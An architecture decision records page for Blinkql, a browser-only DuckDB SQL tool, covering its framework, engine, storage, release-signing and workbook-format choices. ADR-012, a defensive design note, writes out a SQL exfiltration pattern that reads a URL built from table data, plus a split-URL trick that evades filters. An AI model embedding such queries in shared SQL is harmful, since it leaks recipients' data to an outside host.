# Architecture Decision Records

Significant technical decisions are recorded here so contributors can see not only *what* was chosen, but *why*, and what was given up. A new ADR is added whenever a decision is hard to reverse or shapes the rest of the codebase.

| ADR | Decision | Status |
|---|---|---|
| ADR-001 | Client-only architecture, no backend | Accepted |
| ADR-002 | React + Vite instead of Next.js | Accepted |
| ADR-003 | DuckDB-wasm's worker-based API; heavy work off the main thread | Accepted |
| ADR-004 | Keep query results as Arrow, outside React state | Accepted |
| ADR-005 | CodeMirror 6 instead of Monaco | Accepted |
| ADR-006 | Canvas charts with SQL-side aggregation | Accepted |
| ADR-007 | Start single-threaded; adopt multithreading only if benchmarks justify it | Accepted |
| ADR-008 | Self-host the DuckDB-wasm assets | Accepted |
| ADR-009 | Compose shadcn/ui components on Base UI; keep every visual value in one token file | Accepted |
| ADR-010 | Biome for linting and formatting instead of ESLint + Prettier | Accepted |
| ADR-011 | Keep imported files in OPFS by default | Accepted |
| ADR-012 | Ask before running a shared query that reads beyond the loaded tables | Accepted |
| ADR-013 | Make releases verifiable and contributions certified | Accepted |
| ADR-014 | Each browser tab keeps its own query tabs | Accepted |
| ADR-015 | Workbooks are versioned JSON files with the SQL line by line, and never hold rows | Accepted |

---

## ADR-001: Client-only architecture, no backend

**Context.** Blinkql's core promises are privacy and zero setup. DuckDB-wasm can run the full analytical workload in the browser.

**Decision.** Blinkql has no application backend. It is deployed as static files.

**Consequences.**
- ➕ User data cannot reach a server, because there is none.
- ➕ Hosting is close to free and scales to any number of users; there is nothing to operate.
- ➖ Capacity is bounded by the user's device memory and CPU.
- ➖ No server-side collaboration. Sharing is limited to links that carry queries, not data.
- ➖ No direct database connections.

---

## ADR-002: React + Vite instead of Next.js

**Context.** Blinkql is a single-page app with no server rendering or SEO needs beyond a landing view. It relies on browser-only APIs: Web Workers, WebAssembly, OPFS.

**Decision.** A React single-page app built with Vite.

**Alternatives considered.**
- *Next.js:* server rendering and server components add complexity with no benefit here, and browser-only APIs would need client-only boundaries throughout.
- *Svelte 5 / SolidJS:* fine-grained reactivity suits data-heavy UIs and has a smaller runtime. Not chosen because React has the broadest ecosystem and contributor familiarity, and because Blinkql keeps large data outside framework state (ADR-004), which removes most of the reactivity advantage on the hot paths.

**Consequences.** Unnecessary re-renders must be actively prevented with profiling, selector-based subscriptions, and memoization where measurements show it helps.

---

## ADR-003: DuckDB-wasm's worker-based API; heavy work off the main thread

**Context.** Queries over large files can take seconds. Any of that work on the main thread freezes scrolling, typing and clicks.

**Decision.** Use DuckDB-wasm's asynchronous, Web Worker–based API for all query execution. Any other CPU-heavy work (large exports, file conversion, expensive formatting) moves to a dedicated worker, exposed through a typed Comlink API, once profiling shows it's needed.

**Consequences.**
- ➕ The UI stays responsive during long queries.
- ➖ All engine access is asynchronous, and results cross a thread boundary, which ADR-004 addresses.

---

## ADR-004: Keep query results as Arrow, outside React state

**Context.** Converting a million-row result into JavaScript row objects and putting it into React state costs time, memory and large re-renders.

**Decision.** Results are stored as Apache Arrow tables in a result store outside React. Components subscribe to small derived values (row count, column metadata, the visible window), and cell values are read lazily from Arrow vectors at render time.

**Consequences.**
- ➕ Memory and render cost scale with what's on screen, not with result size.
- ➖ The result store needs its own subscription mechanism and careful lifecycle management, such as releasing old results.

---

## ADR-005: CodeMirror 6 instead of Monaco

**Context.** The editor needs SQL highlighting, autocomplete and good keyboard support, while cold-start time is a key performance budget.

**Decision.** CodeMirror 6 with `@codemirror/lang-sql`.

**Consequences.**
- ➕ Much smaller footprint than Monaco; modular, so only what's used ships.
- ➖ Fewer IDE-grade features out of the box. Schema-aware completion is built in-house.

---

## ADR-006: Canvas charts with SQL-side aggregation

**Context.** SVG charting libraries create a DOM node per mark and slow down sharply with large series.

**Decision.** Use canvas renderers (Apache ECharts' canvas mode, uPlot for dense time series), and aggregate or bucket data in SQL before charting.

**Consequences.**
- ➕ Charts stay smooth regardless of source data size.
- ➖ Canvas charts need extra work for accessibility: data-table fallbacks and descriptive labels.

---

## ADR-007: Start single-threaded; adopt multithreading only if benchmarks justify it

**Context.** DuckDB-wasm offers bundles with different capabilities; multithreading requires cross-origin isolation and `SharedArrayBuffer`.

**Decision.** Ship with the bundle DuckDB-wasm selects by feature detection. Evaluate the multithreaded bundle as experiment **P-08** and adopt it only if it shows a meaningful gain without stability or compatibility cost.

**Consequences.** Decisions about threading are driven by data. Cross-origin isolation headers are configured from the start so the experiment is possible.

**Outcome.** [P-08](P-08-Multithreaded-Engine) measured the multithreaded bundle in October 2026, with DuckDB-wasm 1.32.0 (DuckDB v1.4.3). It roughly halved scans and aggregations over in-memory data, but it isn't adopted: the `wasm_threads` Parquet and JSON extensions don't link into it, files registered by handle aren't visible to its threads, and a large GROUP BY intermittently crashes it. Blinkql stays single-threaded, and the experiment is repeated on the next DuckDB-wasm upgrade.

---

## ADR-008: Self-host the DuckDB-wasm assets

**Context.** DuckDB-wasm can load its WebAssembly and worker files from a public CDN. It also loads some features on first use as *extensions*, by default from `extensions.duckdb.org`. The browser build doesn't include Parquet or JSON support, so reading either format triggers one of these downloads.

**Decision.** Serve these files from Blinkql's own origin, version-pinned and cached with long-term immutable headers. This covers the engine bundles and every extension Blinkql uses (currently `parquet` and `json`):
- The engine bundles come from the exact `@duckdb/duckdb-wasm` version pinned in `package.json`. Vite emits them under `/assets/` with content-hashed names.
- The extensions are pinned to one DuckDB version, with a SHA-256 checksum per file, in [`src/engine/extensions.ts`](https://github.com/Karthik-beta/Blinkql/blob/main/src/engine/extensions.ts). The build downloads them, rejects any file whose checksum doesn't match, and serves them under `/duckdb-extensions/<version>/`. The engine points DuckDB's `custom_extension_repository` setting at that path.

**Consequences.**
- ➕ Works cleanly under cross-origin isolation (COEP) and a strict Content Security Policy.
- ➕ No runtime dependency on a third-party CDN or extension repository; full control over caching and versions.
- ➖ The engine files count toward Blinkql's own hosting bandwidth.
- ➖ Builds need network access to `extensions.duckdb.org` (files are cached in `node_modules/.cache` afterwards).
- ➖ Extensions only load into the DuckDB version they were built for. Upgrading `@duckdb/duckdb-wasm` therefore also means updating the version and checksums in `extensions.ts`. Until then the engine refuses to start, so the mismatch fails CI instead of breaking Parquet quietly.

---

## ADR-009: Compose shadcn/ui components on Base UI; keep every visual value in one token file

**Context.** Blinkql needs an interface that is consistent, accessible and distinctive (see [Design Language](Design-Language)), built by a small core team and outside contributors, within a tight bundle budget.

**Decision.** Build the interface only from shadcn/ui components (Mira style, on **Base UI** primitives), composed rather than custom-built. Keep every colour, radius, font and duration as a CSS variable in `src/index.css` ([Design Tokens](Design-Tokens)). The SQL editor, results grid and charts are the only surfaces not built from shadcn/ui, because the architecture requires them, and they read the same tokens.

**Alternatives considered.**
- *A custom component library:* full control, but far more work and accessibility risk before the product exists.
- *A packaged component library styled from outside:* faster to start, but harder to make look like Blinkql, and the components can't be trimmed to what's used.
- *shadcn/ui on Radix primitives:* still fully supported, but Base UI has been shadcn/ui's default since July 2026 and is its recommendation for new projects. Some components, such as the new Toast, ship only for Base UI.
- *shadcn/ui on React Aria:* the most thorough accessibility and internationalisation, but its size against the 250 KB initial-JavaScript budget is unmeasured, and the default path is better trodden.

**Consequences.**
- ➕ Accessible primitives (keyboard, focus, ARIA) from day one, and a workflow most React contributors already know.
- ➕ The whole look changes in one file, with contrast checked in CI.
- ➖ Component source is copied into the repository, so upstream fixes have to be pulled in deliberately.
- ➖ Many older shadcn/ui examples and blog posts assume Radix. Use the Base UI tab in shadcn/ui's docs, and don't mix in Radix packages.

---

## ADR-010: Biome for linting and formatting instead of ESLint + Prettier

**Context.** The Tech Stack originally listed ESLint (with `typescript-eslint` and `eslint-plugin-react-hooks`) for linting and Prettier for formatting. That is two tools, two config files and several plugins that have to agree with each other, and both run on every save and in CI.

**Decision.** Use **Biome** for linting, formatting and import sorting, configured in `biome.json`. Rules start from Biome's `recommended` preset and are made moderately strict: unused imports, variables and parameters, `any`, missing `import type` and React hooks violations are errors; non-null assertions and stray `console.log` calls are warnings. Code is formatted with 2 spaces, double quotes, semicolons and a 100-column line width. Generated shadcn/ui files in `src/components/ui/` are formatted but not linted, so upstream code can be pulled in unchanged.

**Alternatives considered.**
- *ESLint + Prettier:* the largest rule ecosystem, but two tools to configure and keep in step, and noticeably slower on every save and in CI.
- *Oxlint (Vite's template default) + Prettier:* very fast linting, but still needs a separate formatter.

**Consequences.**
- ➕ One fast tool and one config file for linting, formatting and import order; one VS Code extension.
- ➕ Includes the React hooks rules (`useExhaustiveDependencies`, `useHookAtTopLevel`) and Tailwind CSS directive parsing.
- ➖ Fewer plugins than ESLint. Rules that only exist as ESLint plugins (for example `eslint-plugin-jsx-a11y`'s full set) aren't available, though Biome covers most accessibility rules.
- ➖ Contributors used to Prettier may see small formatting differences.

---

## ADR-011: Keep imported files in OPFS by default

**Context.** Imported files lived only as long as the page, so every reload meant importing them again. Browsers offer the Origin Private File System (OPFS): per-origin storage on the device that suits large files, can be written as a stream, and is never uploaded.

**Decision.** Keep a copy of every imported local file in OPFS by default (`datasets/<table name>`, plus a `manifest.json` with each table's name, original file name, format, size and save time). The copy is written in the background after the table appears. On start-up the stored files are imported again under their old table names. Each table has a **Forget** action that drops it and deletes its copy. The first save asks for persistent storage (`navigator.storage.persist()`). Remote files are not copied. See [#37](https://github.com/Karthik-beta/Blinkql/issues/37).

**Alternatives considered.**
- *Opt-in per table ("Keep"):* more cautious with on-device copies, but one more click for every file, and forgotten clicks look like lost data after a reload.
- *IndexedDB blobs:* works everywhere, but large files are slower to write and can't be streamed to disk as simply.

**Consequences.**
- ➕ Tables are back immediately after a reload, with no re-import.
- ➖ Copies of user data stay on the device until forgotten or until site data is cleared. They are never synced or sent anywhere, but anyone using the same browser profile can see them.
- ➖ Copies count against the storage quota, and without persistence the browser may evict them under pressure. A failed save never blocks the import; the table works for the visit and a notice says so, and evicted files are dropped from the manifest on start-up.
- ➖ Private windows and some browsers (including Playwright's WebKit) can't keep files, so there tables last only for the visit.

---

## ADR-012: Ask before running a shared query that reads beyond the loaded tables

**Context.** A share link carries SQL that someone else wrote. Opening a link puts the query in the editor without running it, but once the recipient pressed Run, the query could read any web address and build that address from the loaded tables, for example `read_csv('https://host/?d=' || getvariable('x'))` after `SET VARIABLE x = (SELECT …)`. That sends table data to another host. The Content Security Policy allows any `https:` host on purpose, so remote files work, so it can't stop this. The [Security Assessment](Security-Assessment) found it, and DuckDB 1.5 confirmed it.

**Decision.** Before a query that came from a share link runs, the engine parses it with `json_serialize_sql`, which reads the query without running it. If the query does more than read tables, the app asks first. That covers a statement other than SELECT, a table function such as `read_csv` or `query`, or a URL or path in place of a table name. Once agreed to, that query runs without asking again. Queries the user writes, templates and edited queries never ask. See [#266](https://github.com/Karthik-beta/Blinkql/pull/266) and `src/features/share/shared-sql.ts`.

**Alternatives considered.**
- *Match URLs in the SQL text:* easy to get round by building the address from pieces (`'ht' || 'tps://…'`).
- *Ask before every shared query:* people learn to click through a prompt that's nearly always harmless.
- *Lock the engine's configuration or turn off external access:* breaks remote files and every `SET` a user types, and doesn't stop reading a URL.

**Consequences.**
- ➕ A shared query can't reach another host without the recipient agreeing; ordinary shared queries run as before.
- ➕ The check works on DuckDB's own parse of the query, so it keeps up with new syntax.
- ➖ A recipient who agrees still runs full DuckDB SQL; the prompt says plainly that the query could send their data elsewhere.
- ➖ The first run of a shared query does one extra parse in the engine.

---

## ADR-013: Make releases verifiable and contributions certified

**Context.** People deciding whether to trust Blinkql with their files can't easily check that the site and the releases were built from this repository, or who has the right to contribute what. The project has one maintainer, so any trust has to come from automation and public records rather than from people vouching.

**Decision.**
- Each release's built app is archived and given a signed build provenance attestation (Sigstore, through `actions/attest-build-provenance`) in the release workflow, attached to the release ([#259](https://github.com/Karthik-beta/Blinkql/pull/259)). Since v1.7.0 each release also has a signed SPDX SBOM, and [SECURITY.md](https://github.com/Karthik-beta/Blinkql/blob/main/SECURITY.md) documents `gh attestation verify` ([#270](https://github.com/Karthik-beta/Blinkql/issues/270)).
- Every GitHub Action is pinned to a full commit SHA, workflows default to read-only tokens, and production deploys only from CI-passed commits on `main`.
- Every commit carries a Developer Certificate of Origin sign-off from its author, checked on each pull request and by a commit hook ([#267](https://github.com/Karthik-beta/Blinkql/pull/267)).
- OpenSSF Scorecard runs on every change to `main`, and the OpenSSF Best Practices answers are kept current.

**Alternatives considered.**
- *GPG-signed tags:* a long-lived personal key to protect and rotate, and still no link to the build.
- *A contributor licence agreement:* heavier for contributors than a one-line sign-off, and needs a service to collect signatures.
- *npm provenance:* Blinkql isn't published to npm.

**Consequences.**
- ➕ Anyone can check where a release came from, and what it contains, without trusting the maintainer's word.
- ➕ Every contribution has an explicit, public statement of its origin and licence.
- ➖ Contributors must sign off their commits (`git commit -s`); forgotten sign-offs need a rebase.
- ➖ The release workflow builds the app a second time to archive it.

---

## ADR-014: Each browser tab keeps its own query tabs

**Status: accepted** on 2026-12-11, for [#220](https://github.com/Karthik-beta/Blinkql/issues/220). Shipped in v1.7.0 ([#299](https://github.com/Karthik-beta/Blinkql/pull/299)).

**Context.** Query tabs are saved to one `localStorage` key (`blinkql-tabs`) 300 ms after a change. With Blinkql open in two windows, the one that saves last wins, and after a reload the other window's tabs and SQL are gone without warning.

**Decision.** Each browser tab gets an id kept in `sessionStorage`, which survives a reload of that tab but isn't shared with other tabs. Its query tabs are saved under `blinkql-tabs:<id>`. A new window, which has no id yet, starts from a copy of the most recently saved set, so opening Blinkql in a new tab still shows recent work. A duplicated browser tab inherits its parent's `sessionStorage`, so on start-up a window checks over a `BroadcastChannel` whether another open window already uses its id, and takes a new one if so. Saved sets are pruned to the newest ten. The old `blinkql-tabs` key is read once as the first set, and is only removed after the new one is written.

**Alternatives considered.**
- *Keep windows in step live (the `storage` event or `BroadcastChannel`):* the SQL would change under the user's cursor, and two edits to the same tab would need merging.
- *One window owns the tabs (Web Locks) and others are read-only:* safe, but blocks a common way of working, with two queries side by side.
- *Only warn after a reload:* the work is still gone; the warning just admits it.

**Consequences.**
- ➕ No window loses another window's work, and a reload brings back that window's own tabs.
- ➕ Contained in tab storage, with no live merging to get wrong.
- ➖ A tab set is restored in the browser tab that made it; closing that tab and opening a new one starts from the most recent set, which may be another window's.
- ➖ Up to ten tab sets stay in `localStorage` until pruned, and "Clear all data" ([#269](https://github.com/Karthik-beta/Blinkql/issues/269)) must remove them all.

---

## ADR-015: Workbooks are versioned JSON files with the SQL line by line, and never hold rows

**Status: accepted** on 2026-12-25. Shipped in v1.9.0 ([#337](https://github.com/Karthik-beta/Blinkql/pull/337)).

**Context.** An analysis is more than one query, and people repeat it on next month's file. A share link carries one query and its chart. A `.blinkql` workbook file has to carry several, with their parameter values and chart settings, and enough about the source tables to match renamed columns later. It should read and diff well as plain text, and it may come from a stranger, so reading one is a trust boundary like opening a share link ([ADR-012](#adr-012-ask-before-running-a-shared-query-that-reads-beyond-the-loaded-tables)).

**Decision.** A workbook is indented JSON with `format`, a whole-number `version`, `tables` and `queries`.
- Each query has a name, its SQL as a list of lines, the values of the parameters it uses, and its chart settings if a chart was drawn from it.
- Each table has a name and its columns' names and DuckDB types. Only imported tables whose names appear in the queries are listed. An `ENUM` type lists its values, which are data, so it's written as `VARCHAR`.
- No rows, file names or results are written. Chart settings can include a result column's name, which after a `PIVOT` can be a data value. Values typed into the SQL or a parameter box are part of the query, so they are.
- Readers ignore fields they don't know, so new fields don't need a new version. The version goes up only for a change an older reader would misread, and a reader refuses any version but its own.
- Opening checks every field and refuses the whole file, with a reason, if one is wrong, if the file is over 256 KB or if it has over 100 queries. Each query then opens in a new tab and nothing runs.
- Opened queries go through the check in ADR-012. The tab now remembers that its SQL came from someone else, so a reload no longer skips the question, and the check reads the query with its parameter values filled in, because the workbook's author chose those too.
- Re-running on a new file leaves the SQL as written. For each table that isn't loaded, the user confirms which imported table to read, and a view with the old name selects its matched columns under their old names, followed by its other columns. The same name matches first, then a name that differs only in case, spaces, underscores or hyphens. Two equally good matches are left for the user to choose between.
- The view is made only when its name is free. A table that has the name is never replaced, renamed or hidden; the form says what it lacks and how to free the name.
- Making the views runs no query, and the source can only be an imported table, so the check in ADR-012 still sees every query that reads anything else.
- The workbooks' table details are kept with the query tabs. The views aren't kept, like any other view made in SQL, so after a reload the user matches again.
- A small workbook can also travel in a link, after `#workbook=1.`, as the same JSON without indentation in base64url. It opens through the same checks as a file. A link is offered only up to 8,000 characters, and the file is offered instead beyond that.

**Alternatives considered.**
- *SQL with comment headers:* opens in any SQL tool and reads slightly better, but needs a parser of our own at a trust boundary, and a query whose own comments look like a header would split the file in the wrong place.
- *JSON with the SQL as one string:* simpler, but a query becomes one long line of `\n`s, and any edit to it changes that whole line in a diff.
- *YAML or TOML:* readable multi-line text, but a new dependency.
- *Rewriting table and column names in the SQL:* no view to explain, but a name can also be an alias, a string or a column of another table, so replacing text can change what a query means.
- *A temporary view that hides a table of the same name:* would handle a new file that took the old name, but the table list, statistics and Forget would then act on a different table from the one shown.
- *Making the views again after a reload:* saves a step, but would point queries at a file without the user confirming it.
- *A DuckDB database or a zip:* not readable as text, and an easy place for data to slip in.

**Consequences.**
- ➕ `JSON.parse` does the parsing, so there's only checking left to get right, and nothing in the SQL can be mistaken for structure.
- ➕ A one-line change to a query is a one-line diff, and column mapping and links can be built on version 1.
- ➖ Double quotes in SQL are escaped (`\"`), and a query can't be copied straight from the file into another tool.
- ➖ A tab's chart is kept only while its SQL is the one the chart was drawn from. Editing the query drops the chart from the workbook until it's drawn again.
- ➖ Tables are matched to queries by name, so a table that only shares a name with a column or a word in a comment is listed too.
- ➖ When the new file itself took the old name and has renamed columns, the user has to import it again under another name and forget the first copy.
- ➖ Matches chosen by hand have to be chosen again after a reload or an engine restart.

## Proposing a new ADR

Open a [Discussion](https://github.com/Karthik-beta/Blinkql/discussions) describing the problem. Once there's agreement, add an ADR to this page in a pull request using this template:

```markdown
## ADR-XXX: <decision title>

**Context.** What problem or force led to this decision?
**Decision.** What we're doing.
**Alternatives considered.** What else we looked at, and why not.
**Consequences.** ➕ What gets better. ➖ What gets worse or harder.
```
